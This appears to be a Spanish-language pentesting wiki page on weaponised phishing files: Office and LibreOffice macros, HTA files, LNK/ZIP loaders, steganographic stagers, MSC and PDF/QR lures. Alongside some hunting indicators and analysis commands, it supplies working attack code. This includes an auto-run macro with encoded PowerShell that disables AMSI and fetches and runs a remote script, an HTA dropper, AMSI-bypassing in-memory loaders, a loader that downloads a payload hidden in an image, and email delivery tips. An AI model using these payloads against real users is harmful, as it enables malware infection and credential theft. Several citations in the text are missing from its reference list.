# <span class="translation-source-anchor" id="phishing-files--documents"></span>Archivos y documentos de phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Documentos de Office

Microsoft Word valida los datos del archivo antes de abrirlo. La validación se realiza identificando la estructura de los datos según el estándar OfficeOpenXML. Si se produce algún error durante la identificación de la estructura de datos, no se abrirá el archivo analizado.

Por lo general, los archivos de Word que contienen macros usan la extensión `.docm`. Sin embargo, es posible cambiar la extensión del archivo y conservar la capacidad de ejecutar macros.\
Por ejemplo, los archivos RTF no admiten macros por diseño, pero Microsoft Word puede abrir un archivo DOCM cuya extensión se haya cambiado a RTF y ejecutar sus macros.\
Los mismos mecanismos y elementos internos se aplican a todos los programas de la suite Microsoft Office (Excel, PowerPoint, etc.).

Puedes usar el siguiente comando para comprobar qué extensiones ejecutan algunos programas de Office:

```bash
assoc | findstr /i "word excel powerp"
```

Los archivos DOCX que hacen referencia a una plantilla remota (Archivo –Opciones –Complementos –Administrar: Plantillas –Ir) que incluye macros también pueden «ejecutar» macros.

### <span class="translation-source-anchor" id="external-image-load"></span>Carga de imágenes externas

Ve a: _Insertar --> Elementos rápidos --> Campo_\
_**Categorías**: Vínculos y referencias, **Nombres de campo**: includePicture, y **Nombre de archivo o URL**:_ http://<ip>/whatever

![Documentos de Office - Carga de imágenes externas: Ve a: Insertar -- Elementos rápidos -- Campo](<../../images/image (155).png>)

Para analizar un documento recibido en lugar de crear uno, consulta [Análisis de macros VBA: código basura y UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Puerta trasera mediante macros

Es posible usar macros para ejecutar código arbitrario desde el documento.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Funciones de carga automática

Cuanto más comunes sean, más probable será que el antivirus las detecte.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Ejemplos de código de macros

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` con fragmentos de la carga útil en las celdas

Una macro `.xlsm` puede guardar un ejecutable codificado en las celdas de una hoja de cálculo en lugar de en el código fuente de VBA. En el ejemplo descrito, `Workbook_Open` llama a una rutina que concatena el contenido en Base64 desde `Sheets("Sheet 1").Range("D11")` hacia abajo hasta encontrar una celda vacía, lo decodifica, lo escribe en `%ProgramData%` y lo ejecuta. La macro debe estar habilitada o tener permiso para ejecutarse automáticamente; el fragmento solo muestra la reconstrucción desde las celdas, no las funciones auxiliares de decodificación y escritura del archivo.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

La rutina descrita escribe y ejecuta el archivo solo cuando `Dir(payload) = ""`. Si esa ruta ya existe, omite ambas acciones en las aperturas posteriores.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Eliminar metadatos manualmente

Ve a **Archivo > Información > Inspeccionar documento > Inspeccionar documento**, lo que abrirá el Inspector de documento. Haz clic en **Inspeccionar** y luego en **Quitar todo** , junto a **Propiedades del documento e información personal**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Extensión DOC

Cuando termines, selecciona el menú desplegable **Guardar como tipo** y cambia el formato de **`.docx`** a **Word 97-2003 `.doc`**.\
Hazlo porque **no puedes guardar macros dentro de un `.docx`** y existe un **estigma** **en torno a** la extensión habilitada para macros **`.docm`** (p. ej., el icono de miniatura tiene un enorme `!` y algunas pasarelas web o de correo electrónico los bloquean por completo). Por lo tanto, esta **antigua extensión `.doc` es el mejor compromiso**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Generadores de macros maliciosas

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Generador de macros Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Macros de ejecución automática de LibreOffice ODT (Basic)

Los documentos de LibreOffice Writer pueden incorporar macros de Basic y ejecutarlas automáticamente al abrir el archivo vinculando la macro al evento **Abrir documento** (Herramientas → Personalizar → Eventos → Abrir documento → Macro…).<sup>[[1]](#references)</sup> Una macro sencilla de shell inversa tiene este aspecto:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Observa las comillas dobles (`""`) dentro de la cadena: LibreOffice Basic las usa para escapar comillas literales, así que las cargas útiles que terminan en `...==""")` mantienen equilibrados tanto el comando interno como el argumento de Shell.

Consejos de entrega:

- Guárdalo como `.odt` y vincula la macro al evento del documento para que se ejecute inmediatamente al abrirlo.
- Al enviar correo con `swaks`, usa `--attach @resume.odt` (el `@` es necesario para que se envíen los bytes del archivo, y no la cadena del nombre, como adjunto). Esto es fundamental al abusar de servidores SMTP que aceptan destinatarios `RCPT TO` arbitrarios sin validarlos.

## <span class="translation-source-anchor" id="hta-files"></span>Archivos HTA

Una HTA es un programa de Windows que **combina HTML y lenguajes de scripting (como VBScript y JScript)**. Genera la interfaz de usuario y se ejecuta como una aplicación «totalmente confiable», sin las restricciones del modelo de seguridad de un navegador.

Una HTA se ejecuta mediante **`mshta.exe`**, que normalmente se **instala** junto con **Internet Explorer**, por lo que **`mshta` depende de IE**. Por lo tanto, si se ha desinstalado, no será posible ejecutar HTA.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Tarjetas de adjuntos falsas en correos HTML

Un correo HTML puede imitar la tarjeta de vista previa de adjuntos nativa de un proveedor en lugar de incluir un adjunto real. Talos observó una tarjeta de Gmail reconstruida a partir de cuatro partes MIME PNG en línea codificadas en Base64. Todo el elemento visual estaba envuelto en un único ancla, y un valor de destinatario en `?m=<target-id>` permitía el seguimiento por destinatario. El enlace empezaba por `//` en lugar de `http://` o `https://`; los navegadores resuelven ese formato relativo al protocolo, pero los extractores de URL que solo detectan URL completas pueden pasarlo por alto.<sup>[[11]](#references)</sup>

Durante el análisis, inspecciona el MIME sin procesar en lugar de confiar en la lista de adjuntos representada. Reconstruye cómo las partes de imagen en línea forman la tarjeta visual, identifica el ancla que la contiene y normaliza los valores `href` relativos al protocolo antes de extraer las URL.<sup>[[11]](#references)</sup>

Para probar la suplantación del remitente del sobre o de los encabezados y la alineación de DMARC, consulta [Contramedidas contra la suplantación de correo SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Forzar la autenticación NTLM

Hay varias formas de **forzar la autenticación NTLM «remotamente»**; por ejemplo, se podrían añadir **imágenes invisibles** a correos electrónicos o a contenido HTML al que accederá el usuario (¿incluso mediante un ataque MitM por HTTP?). O enviar a la víctima la **dirección de archivos** que **desencadenarán** una **autenticación** con solo **abrir la carpeta.**

**Consulta estas ideas y más en las siguientes páginas:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relevo NTLM

Recuerda que no solo puedes robar el hash o la autenticación, sino también **realizar ataques de retransmisión NTLM**:

- [**Ataques de retransmisión NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (retransmisión NTLM a certificados)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Acceso directo a `ftp.exe` para preparar comandos locales

Un acceso directo puede iniciar `ftp.exe -s:icon.ico` con un archivo de comandos de texto disfrazado con una extensión de imagen.<sup>[[12]](#references)</sup> La opción `-s:` lee comandos FTP locales; en Windows 8 y versiones posteriores, ese archivo debe estar codificado en UTF-8.<sup>[[13]](#references)</sup> Una línea que comienza con `!` ejecuta un comando local mediante `cmd /c`, sin enviar ese comando a un servidor FTP. No se requiere una conexión FTP para esta vía de ejecución local.<sup>[[14]](#references)</sup> En la cadena documentada, el script FTP llegaba a un segundo archivo de comandos. La línea `!` completa es importante: `!more res.ico` por sí sola muestra el archivo, mientras que una canalización a `cmd` ejecuta su contenido.<sup>[[12]](#references)[[14]](#references)</sup>

La misma cadena usaba una tarea periódica para volver a leer un archivo de comandos modificable, en lugar de instalar un nuevo ejecutable con cada actualización. La acción de la tarea era `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; el archivo contenía un comando que obtenía instrucciones al ejecutarse. Una variante relacionada descargaba un archivo de comandos sustituto antes de la ejecución programada. El archivo debe estar presente y ser legible cuando se active la tarea; `conhost` no eleva la tarea más allá del token de usuario configurado.<sup>[[12]](#references)</sup> Consulta [ejecución mediante tareas programadas](../../windows-hardening/lateral-movement/atexec.md) para conocer el funcionamiento de las tareas.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Acceso directo en VHDX con MSI oculto y documento señuelo

Un VHDX montado puede mostrar un acceso directo LNK visible y mantener ocultos un MSI y una hoja de cálculo señuelo en el mismo volumen. En la cadena documentada, el LNK usaba `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. El separador `&` abre el señuelo aunque falle el comando del instalador; abrir el documento no demuestra que la instalación se haya realizado correctamente. Se trata de una variante de entrega de la [ejecución mediante acciones personalizadas de MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), no de una escalada de privilegios de MSI por sí sola.<sup>[[12]](#references)</sup>

Para este MSI, `CustomAction.Type` **194** combina un EXE almacenado en la tabla `Binary` (**2**) con las opciones de ignorar el código de retorno (**64**) y ejecución asíncrona (**128**). La combinación **64 + 128** significa que Windows Installer no espera a que el EXE termine; la opción 128 por sí sola esperaría al final de la secuencia.<sup>[[15]](#references)[[16]](#references)</sup> Comprueba el valor `Source` de la acción con la tabla `Binary` y su ubicación en `InstallExecuteSequence` antes de atribuir la ejecución a ese EXE incrustado.<sup>[[12]](#references)[[15]](#references)</sup> Una [ruta UNC de WebDAV puede entregar un MSI remoto](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), pero se trata de un punto de entrada diferente.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Cargadores LNK + cargas útiles incrustadas en ZIP (cadena sin archivos)

Las campañas muy eficaces distribuyen un ZIP que contiene dos documentos señuelo legítimos (PDF/DOCX) y un archivo .lnk malicioso. El truco consiste en que el cargador real de PowerShell está almacenado dentro de los bytes sin procesar del ZIP, después de un marcador único, y el .lnk lo extrae y lo ejecuta íntegramente en memoria.<sup>[[2]](#references)</sup>

Flujo típico implementado por el comando de PowerShell de una sola línea del .lnk:

1) Localiza el ZIP original en rutas habituales: Escritorio, Descargas, Documentos, %TEMP%, %ProgramData% y el directorio principal del directorio de trabajo actual.
2) Lee los bytes del ZIP y busca un marcador codificado (p. ej., xFIQCV). Todo lo que sigue al marcador es la carga útil de PowerShell incrustada.
3) Copia el ZIP en %ProgramData%, lo extrae allí y abre el señuelo .docx para dar una apariencia legítima.
4) Omitir AMSI para el proceso actual: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Desofusca la siguiente etapa (p. ej., elimina todos los caracteres #) y la ejecuta en memoria.

Esqueleto de ejemplo en PowerShell para extraer y ejecutar la etapa incrustada:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Notas
- La distribución suele abusar de subdominios de PaaS de buena reputación (p. ej., *.herokuapp.com) y puede restringir el acceso a las cargas útiles (servir ZIP benignos según la IP/UA).
- La siguiente etapa suele descifrar código de shellcode en base64/XOR y ejecutarlo mediante Reflection.Emit + VirtualAlloc para minimizar los rastros en disco.

Persistencia utilizada en la misma cadena
- Secuestro de COM TypeLib del control Microsoft Web Browser para que IE/Explorer o cualquier aplicación que lo integre vuelva a iniciar automáticamente la carga útil.<sup>[[2]](#references)[[4]](#references)</sup> Consulta aquí los detalles y los comandos listos para usar:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Archivos ZIP que contienen la cadena de marcador ASCII (p. ej., xFIQCV) añadida a los datos del archivo.
- .lnk que enumera las carpetas principales y de usuario para localizar el ZIP y abre un documento señuelo.
- Manipulación de AMSI mediante `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Conversaciones comerciales prolongadas que terminan con enlaces alojados en dominios PaaS de confianza.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Señuelo LNK primero → persistencia mediante tarea programada → carga lateral de un CPL de confianza

Otro patrón recurrente es un **.lnk que se hace pasar por un documento`.lnk`** y abre de inmediato un señuelo benigno mientras prepara la cadena real en segundo plano.<sup>[[3]](#references)</sup>

Flujo de trabajo observado:
1. El acceso directo **se hace pasar por un PDF** y utiliza `conhost.exe` o un proxy similar para iniciar un descargador de PowerShell ofuscado.
2. PowerShell fragmenta tokens evidentes (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), por lo que las detecciones simples que buscan `iwr`, `gci`, `ren`, `cpi` o `schtasks` no detectan el comando.
3. El programa de preparación descarga primero el **documento señuelo**, lo abre para la víctima y luego reconstruye los archivos maliciosos en segundo plano.
4. Las cargas útiles pueden escribirse con **extensiones engañosas** y luego renombrarse eliminando caracteres de relleno, para retrasar la aparición de artefactos evidentes como `.exe` / `.cpl`.
5. La persistencia se establece mediante una **tarea programada que se ejecuta cada minuto** y que inicia un binario host de confianza desde una ruta en la que el usuario puede escribir.

Indicios mínimos para buscar en este patrón:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Una estructura de preparación útil que conviene reconocer es:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` o `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Por qué la segunda etapa es sigilosa

En el estudio de caso de Rapid7, la tarea programada iniciaba repetidamente **`Fondue.exe`** desde `C:\Users\Public\`. Como **`APPWIZ.cpl`** se preparó junto a él y exportaba **`RunFODW`**, el binario de Microsoft de confianza cargó lateralmente el CPL del atacante en lugar de la copia legítima del sistema.

A continuación, el CPL:
- Lee un bloque **AES-256-CBC** de `C:\Windows\Tasks\editor.dat`
- Lo descifra mediante **CNG de Windows / `bcrypt.dll`**
- Asigna memoria ejecutable y copia el shellcode descifrado
- Lo ejecuta indirectamente pasando el puntero al shellcode como función de devolución de llamada de **`EnumUILanguagesW`**

Vale la pena buscar por separado este último paso: el malware suele evitar un salto directo como `((void(*)())buf)()` y, en su lugar, abusa de una **API de Win32 legítima que acepta funciones de devolución de llamada** para transferir la ejecución.

La carga útil descifrada en esta campaña era shellcode **Donut** , que luego cargó la PE final por completo en memoria y parcheó **AMSI/WLDP/ETW** en el proceso actual antes de transferir la ejecución. Para obtener más información sobre la carga lateral y el procesamiento posterior en memoria, consulta:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Pistas prácticas para la búsqueda:
- Un `.lnk` que inicia `powershell.exe` o `conhost.exe`, seguido de un documento señuelo visible.
- Descargas de corta duración a **`C:\Users\Public\`** , seguidas de cambios de nombre inmediatos desde extensiones sin sentido.
- Tareas programadas con nombres anodinos como `GoogleErrorReport` que se ejecutan desde **directorios en los que el usuario puede escribir**.
- Binarios de confianza que cargan archivos **`.cpl` / `.dll`** desde el mismo directorio ajeno al sistema.
- Bloques de texto Base64 escritos en **`C:\Windows\Tasks\`** y luego leídos por el módulo cargado lateralmente.

Para cargar applets de forma remota directamente en lugar de instalarlos localmente mediante carga lateral de CPL, consulta [Applets del Panel de control mediante WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Cargas útiles delimitadas mediante esteganografía en imágenes (stager de PowerShell)

Las cadenas recientes de carga distribuyen un JavaScript/VBS ofuscado que decodifica y ejecuta un stager de PowerShell en Base64. Ese stager descarga una imagen (a menudo GIF) que contiene una DLL de .NET codificada en Base64 y oculta como texto plano entre marcadores únicos de inicio y fin. El script busca estos delimitadores (ejemplos encontrados en la práctica: «<<sudo_png>> … <<sudo_odt>>>»), extrae el texto intermedio, lo decodifica de Base64 a bytes, carga el ensamblado en memoria e invoca un método de entrada conocido con la URL de C2.<sup>[[5]](#references)</sup>

Flujo de trabajo
- Etapa 1: dropper JS/VBS archivado → decodifica el Base64 incrustado → inicia un stager de PowerShell con -nop -w hidden -ep bypass.
- Etapa 2: el stager de PowerShell → descarga una imagen, extrae el Base64 delimitado por marcadores, carga la DLL de .NET en memoria y llama a su método (p. ej., VAI), pasando la URL de C2 y las opciones.
- Etapa 3: el cargador obtiene la carga útil final y normalmente la inyecta mediante el vaciado de procesos en un binario de confianza (habitualmente MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Obtén más información sobre el vaciado de procesos y la ejecución mediante proxy de utilidades de confianza aquí:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Ejemplo de PowerShell para extraer una DLL de una imagen e invocar un método de .NET en memoria:

<details>
<summary>Extractor y cargador de cargas útiles esteganográficas de PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Notas
- Esto corresponde a ATT&CK T1027.003 (esteganografía/ocultación de marcadores).<sup>[[6]](#references)</sup> Los marcadores varían según la campaña.
- La elusión de AMSI/ETW y la desofuscación de cadenas suelen aplicarse antes de cargar el ensamblado.
- Búsqueda de amenazas: analiza las imágenes descargadas para encontrar delimitadores conocidos; identifica los casos en que PowerShell accede a imágenes y decodifica inmediatamente bloques de Base64.

Consulta también las herramientas de esteganografía y las técnicas de extracción:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Droppers JS/VBS → preparación de PowerShell mediante Base64

Una etapa inicial recurrente consiste en un archivo `.js` o `.vbs` pequeño y muy ofuscado, incluido en un archivo comprimido. Su único propósito es decodificar una cadena Base64 incrustada e iniciar PowerShell con `-nop -w hidden -ep bypass` para preparar la siguiente etapa a través de HTTPS.<sup>[[5]](#references)</sup>

Lógica básica (abstracta):
- Leer el contenido del propio archivo
- Localizar un bloque Base64 entre cadenas basura
- Decodificarlo como PowerShell ASCII
- Ejecutarlo con `wscript.exe`/`cscript.exe` invocando `powershell.exe`

Indicadores para la búsqueda de amenazas
- Archivos adjuntos JS/VBS archivados que inician `powershell.exe` con `-enc`/`FromBase64String` en la línea de comandos.
- `wscript.exe` inicia `powershell.exe -nop -w hidden` desde rutas temporales del usuario.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Documentos MSC como contenedores de ejecución (GrimResource)

Los archivos de Microsoft Management Console (`.msc`) son definiciones de consola XML que normalmente abre `mmc.exe`. **GrimResource** aprovecha una referencia de `StringTable` a un recurso de `apds.dll` que contiene una antigua vulnerabilidad XSS, por lo que, cuando un usuario abre la consola manipulada, se ejecuta JavaScript dentro de `mmc.exe`. Las muestras observadas combinaron ofuscación basada en `transformNode` con **DotNetToJScript** para instanciar una carga útil de .NET sin recurrir a la vía habitual de las macros de Office.<sup>[[9]](#references)</sup>

Para el análisis estático inicial, trata los archivos MSC no confiables como texto y **no** hagas doble clic en ellos:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Entre los indicadores de alta confianza en tiempo de ejecución están `mmc.exe` cargando el CLR o componentes de script, estableciendo conexiones de red o iniciando `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` o un ejecutable inesperado. El formato es legítimo, por lo que las detecciones deberían correlacionar **origen + contenido XML/script sospechoso + comportamiento de `mmc.exe`** en lugar de bloquear todos los archivos MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>Redireccionadores PDF/QR y selección de cargas útiles

Un PDF no necesita un exploit para resultar útil. Campañas recientes incorporan un **código QR o un enlace normal** en un documento de apariencia inocua, alejan la sesión del navegador de los controles del correo y personalizan el destino con la dirección del destinatario. Microsoft documentó PDF de 2025 cuyos URL de códigos QR eran únicos para cada destinatario y conducían a una infraestructura de robo de credenciales de RaccoonO365; una cadena paralela empleó filtros basados en IP y entorno para devolver una ruta de JavaScript/MSI a ciertos visitantes, pero un PDF inocuo a los escáneres o clientes no autorizados.<sup>[[10]](#references)</sup>

Analiza tanto las acciones del PDF como los códigos QR renderizados. Un código QR puede estar dibujado en formato vectorial, en lugar de almacenarse como una imagen extraíble, así que rasteriza cada página y extrae también las imágenes incrustadas:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Inspecciona los destinos decodificados y las redirecciones desde un sistema de análisis aislado, sin autenticarte. Entre las características útiles para la búsqueda se incluyen los PDF que contienen únicamente un código QR y cuerpos de correo casi vacíos, la dirección de correo del destinatario incrustada en un parámetro de consulta, varias redirecciones a través de servicios de alojamiento reputados y contenido distinto según la IP, la geolocalización, las cookies, el referente o el agente de usuario. Compara las solicitudes con perfiles controlados, porque una única consulta desde un entorno aislado puede recibir solo el señuelo.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Archivos de Windows que roban hashes NTLM

Consulta la página sobre **lugares desde los que robar credenciales NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [HTB Job: macro de LibreOffice → webshell de IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research: campaña ZipLine: un sofisticado ataque de phishing dirigido a empresas estadounidenses](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7: Malware à la Mode: seguimiento de las técnicas de Dropping Elephant a través de una cadena de cargadores con temática china](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Secuestrar TypeLib: nueva técnica de persistencia COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42: el cargador PhantomVAI distribuye una variedad de ladrones de información](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK: esteganografía (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK: vaciado de procesos (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK: ejecución mediante proxy de utilidades de desarrollador de confianza: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs: GrimResource: Microsoft Management Console para el acceso inicial y la evasión](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blog de seguridad de Microsoft: los actores de amenazas aprovechan la temporada de impuestos para desplegar campañas de phishing con temática fiscal](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – cadena de entrega UAT-11587 y puerta trasera Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER amplía su arsenal con PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
